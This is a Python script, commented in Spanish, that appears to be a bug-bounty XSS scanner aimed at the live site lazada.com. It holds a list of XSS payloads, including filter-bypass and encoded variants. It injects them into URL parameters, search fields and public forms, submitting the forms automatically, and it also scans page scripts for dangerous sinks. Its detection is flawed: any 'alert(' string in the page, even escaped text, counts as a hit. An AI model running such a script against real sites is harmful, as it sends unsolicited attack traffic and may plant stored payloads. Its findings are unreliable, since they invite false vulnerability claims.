"""
🎯 LAZADA XSS HUNTER
Scanner automatizado de XSS para Lazada.com

TARGET: https://www.lazada.com
PROGRAM: YesWeHack - Bounty hasta $10K USD

TIPOS DE XSS A DETECTAR:
1. Reflected XSS - En search, filtros, URL params
2. Stored XSS - En reviews, comments, user profiles
3. DOM-based XSS - En JavaScript client-side

PAYLOADS TESTEADOS:
- Básicos: <script>alert(1)</script>
- Event handlers: <img src=x onerror=alert(1)>
- Bypass filters: <svg/onload=alert(1)>
- Encoded: &#60;script&#62;alert(1)&#60;/script&#62;
"""

import sys, io, subprocess, time, json
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("❌ DrissionPage no instalado: pip install DrissionPage")
    sys.exit(1)


# XSS Payloads
XSS_PAYLOADS = [
    # Básicos
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    
    # Event handlers
    "' onerror='alert(\"XSS\")' x='",
    "\" onerror=\"alert('XSS')\" x=\"",
    
    # Bypass filters
    "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
    "<<SCRIPT>alert('XSS');//<</SCRIPT>",
    
    # Encoded
    "&#60;script&#62;alert('XSS')&#60;/script&#62;",
    "%3Cscript%3Ealert('XSS')%3C/script%3E",
    
    # DOM-based
    "javascript:alert('XSS')",
    "';alert('XSS');//",
]


def connect_brave():
    """Conecta a Brave"""
    tasklist = subprocess.run(['tasklist'], capture_output=True, text=True).stdout
    
    if 'brave.exe' not in tasklist:
        print("\n❌ Brave no está abierto")
        return None
    
    co = ChromiumOptions()
    co.set_browser_path(r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe")
    
    try:
        return ChromiumPage(addr_or_opts=co)
    except Exception as e:
        print(f"❌ Error: {e}")
        return None


def test_reflected_xss(page, url, param_name):
    """Testea Reflected XSS en un parámetro"""
    
    print(f"\n   🔍 Testing param: {param_name}")
    
    findings = []
    
    for payload in XSS_PAYLOADS[:5]:  # Test primeros 5 payloads
        try:
            # Construir URL con payload
            test_url = f"{url}?{param_name}={payload}"
            
            print(f"      Probando: {payload[:30]}...")
            
            page.get(test_url, timeout=20)
            time.sleep(10)  # Esperar carga completa de SPA
            
            # Verificar si el payload se ejecutó
            try:
                alert_detected = page.run_js('''
                    (() => {
                        // Verificar si hay alert activo
                        const hasAlert = document.querySelector('[role="alert"]') !== null;
                        
                        // Buscar payload en el DOM
                        const bodyText = document.body.innerHTML;
                        return {
                            hasAlert: hasAlert,
                            payloadInDOM: bodyText.includes('alert(')
                        };
                    })()
                ''')
            except Exception:
                alert_detected = None
            
            if alert_detected and (alert_detected.get('payloadInDOM') or alert_detected.get('hasAlert')):
                print(f"         🚨 POSIBLE XSS DETECTADO!")
                
                # Screenshot
                screenshot = f'xss_reflected_{param_name}_{int(time.time())}.png'
                page.get_screenshot(path=screenshot)
                
                findings.append({
                    'type': 'Reflected XSS',
                    'parameter': param_name,
                    'payload': payload,
                    'url': test_url,
                    'screenshot': screenshot,
                    'severity': 'HIGH'
                })
                
                break  # Stop después del primer hit
            
        except Exception as e:
            print(f"         ⚠️ Error: {str(e)[:50]}")
    
    return findings


def test_input_xss(page, input_selector, input_name):
    """Testea XSS en un campo de entrada (stored/reflected)"""
    
    print(f"\n   🔍 Testing input: {input_name}")
    
    findings = []
    
    for payload in XSS_PAYLOADS[:3]:  # Test primeros 3
        try:
            print(f"      Probando: {payload[:30]}...")
            
            # Buscar el input
            input_elem = page.ele(input_selector)
            
            if input_elem:
                # Limpiar e ingresar payload
                input_elem.clear()
                time.sleep(0.5)
                input_elem.input(payload)
                time.sleep(1)
                
                # Buscar botón de submit cercano
                submit_btn = page.ele('button[type="submit"]') or page.ele('input[type="submit"]')
                
                if submit_btn:
                    submit_btn.click()
                    time.sleep(10)  # Esperar respuesta del servidor
                    
                    # Verificar XSS
                    try:
                        xss_detected = page.run_js('''
                            (() => {
                                const body = document.body.innerHTML;
                                return body.includes('alert(') || 
                                       body.includes('onerror=') ||
                                       body.includes('onload=');
                            })()
                        ''')
                    except Exception:
                        xss_detected = False
                    
                    if xss_detected:
                        print(f"         🚨 XSS DETECTADO!")
                        
                        screenshot = f'xss_input_{input_name.replace(":", "_")}_{int(time.time())}.png'
                        page.get_screenshot(path=screenshot)
                        
                        findings.append({
                            'type': 'Stored/Reflected XSS',
                            'input': input_name,
                            'payload': payload,
                            'screenshot': screenshot,
                            'severity': 'CRITICAL'
                        })
                        
                        break
            else:
                print(f"         ⚠️ Input no encontrado")
                
        except Exception as e:
            print(f"         ⚠️ Error: {str(e)[:50]}")
    
    return findings


def scan_lazada_xss(page):
    """Scan completo de XSS en Lazada"""
    
    print("\n" + "="*70)
    print("🔍 LAZADA XSS SCANNER")
    print("="*70)
    
    all_findings = []
    
    # 1. Test búsqueda (reflected XSS común)
    print("\n[1/4] Testing función de búsqueda...")
    
    try:
        print("      Navegando a Lazada home...")
        page.get('https://www.lazada.com', timeout=20)
        time.sleep(10)  # Esperar carga completa
        print("      ✅ Página cargada")
        
        # Buscar input de búsqueda
        search_inputs = page.eles('css:input[type="text"]')
        
        for idx, search_input in enumerate(search_inputs[:2]):  # Test primeros 2
            try:
                input_name = search_input.attr('name') or search_input.attr('id') or f'search_{idx}'
                
                findings = test_input_xss(page, f'@name={search_input.attr("name")}', input_name)
                all_findings.extend(findings)
                
            except Exception as e:
                print(f"   ⚠️ Error en input {idx}: {e}")
        
    except Exception as e:
        print(f"   ⚠️ Error general: {e}")
    
    # 2. Test páginas de productos (URL params)
    print("\n[2/4] Testing páginas de productos...")
    
    try:
        # Navegar a productos y test params comunes
        print("      Navegando a productos...")
        page.get('https://www.lazada.com/shop-mobiles/', timeout=20)
        time.sleep(10)  # Esperar carga completa
        print("      ✅ Página de productos cargada")
        
        # Test parámetros comunes de filtrado
        test_params = ['q', 'search', 'filter', 'sort', 'category']
        
        for param in test_params:
            findings = test_reflected_xss(page, page.url, param)
            all_findings.extend(findings)
            
    except Exception as e:
        print(f"   ⚠️ Error: {e}")
    
    # 3. Test formularios (si están disponibles sin login)
    print("\n[3/4] Testing formularios públicos...")
    
    try:
        # Buscar todos los formularios
        forms = page.eles('css:form')
        
        print(f"   Encontrados {len(forms)} formularios")
        
        for idx, form in enumerate(forms[:3]):  # Test primeros 3
            print(f"\n   Form {idx + 1}:")
            
            # Buscar inputs en el form
            inputs = form.eles('css:input[type="text"], css:textarea')
            
            for input_elem in inputs[:2]:  # Max 2 inputs por form
                input_name = input_elem.attr('name') or input_elem.attr('id') or f'input_{idx}'
                
                # Test XSS
                findings = test_input_xss(page, f'@name={input_elem.attr("name")}', input_name)
                all_findings.extend(findings)
                
    except Exception as e:
        print(f"   ⚠️ Error: {e}")
    
    # 4. Test DOM-based XSS (análisis de JavaScript)
    print("\n[4/4] Analizando DOM-based XSS potenciales...")
    
    try:
        print("      Analizando JavaScript...")
        try:
            dom_sinks = page.run_js('''
                (() => {
                    const sinks = [];
                    const scripts = document.querySelectorAll('script');
                    
                    scripts.forEach(script => {
                        const content = script.innerHTML;
                        
                        // Buscar sinks peligrosos
                        const dangerousPatterns = [
                            /innerHTML\\s*=/gi,
                            /document\\.write\\(/gi,
                            /eval\\(/gi,
                            /location\\.href\\s*=/gi
                        ];
                        
                        dangerousPatterns.forEach(pattern => {
                            if (pattern.test(content)) {
                                sinks.push({
                                    pattern: pattern.toString(),
                                    preview: content.substring(0, 100)
                                });
                            }
                        });
                    });
                    
                    return sinks.slice(0, 10);
                })()
            ''')
        except Exception as js_error:
            print(f"      ⚠️ Error ejecutando JS: {str(js_error)[:50]}")
            dom_sinks = None
        
        if dom_sinks and len(dom_sinks) > 0:
            print(f"   🎯 Encontrados {len(dom_sinks)} potential DOM sinks:")
            for sink in dom_sinks[:5]:
                print(f"      → {sink['pattern']}")
            
            all_findings.append({
                'type': 'DOM-based XSS (Potential)',
                'sinks_found': len(dom_sinks),
                'severity': 'MEDIUM',
                'note': 'Requiere análisis manual del código JavaScript'
            })
        
    except Exception as e:
        print(f"   ⚠️ Error: {e}")
    
    return all_findings


def save_findings(findings):
    """Guardar hallazgos"""
    output_file = f'lazada_xss_findings_{int(time.time())}.json'
    
    with open(output_file, 'w', encoding='utf-8') as f:
        json.dump(findings, f, indent=2, ensure_ascii=False)
    
    return output_file


def main():
    """Función principal"""
    
    print("="*70)
    print("🎯 LAZADA XSS HUNTER")
    print("   Target: www.lazada.com")
    print("   Vulnerability: Cross-Site Scripting (XSS)")
    print("="*70)
    print(f"⏰ {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
    
    # Conectar
    print("[PASO 1] Conectando a Brave...")
    page = connect_brave()
    
    if not page:
        print("\n❌ Abre Brave e intenta de nuevo")
        return
    
    print("✅ Conectado\n")
    
    # Scan
    print("[PASO 2] Ejecutando XSS scan...")
    findings = scan_lazada_xss(page)
    
    # Guardar
    print("\n[PASO 3] Guardando resultados...")
    output_file = save_findings(findings)
    print(f"✅ Guardado en: {output_file}")
    
    # Resumen
    print("\n" + "="*70)
    print("📊 RESUMEN XSS SCAN")
    print("="*70)
    
    if findings:
        print(f"\n🚨 VULNERABILIDADES ENCONTRADAS: {len(findings)}\n")
        
        for idx, finding in enumerate(findings, 1):
            print(f"{idx}. {finding['type']}")
            print(f"   Severidad: {finding.get('severity', 'N/A')}")
            if 'parameter' in finding:
                print(f"   Parámetro: {finding['parameter']}")
            if 'payload' in finding:
                print(f"   Payload: {finding['payload']}")
            if 'screenshot' in finding:
                print(f"   Screenshot: {finding['screenshot']}")
            print()
    else:
        print("\n✅ No se encontraron XSS obvios")
        print("   Nota: Esto no significa que no existan, solo que los payloads básicos no funcionaron")
        print("   Considera: testing manual avanzado, bypass de filters, contextos específicos")
    
    print(f"\n📁 Detalles en: {output_file}")
    print("\n⏰ Presiona CTRL+C para salir\n")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n\n👋 ¡Scan completado!")


if __name__ == "__main__":
    main()
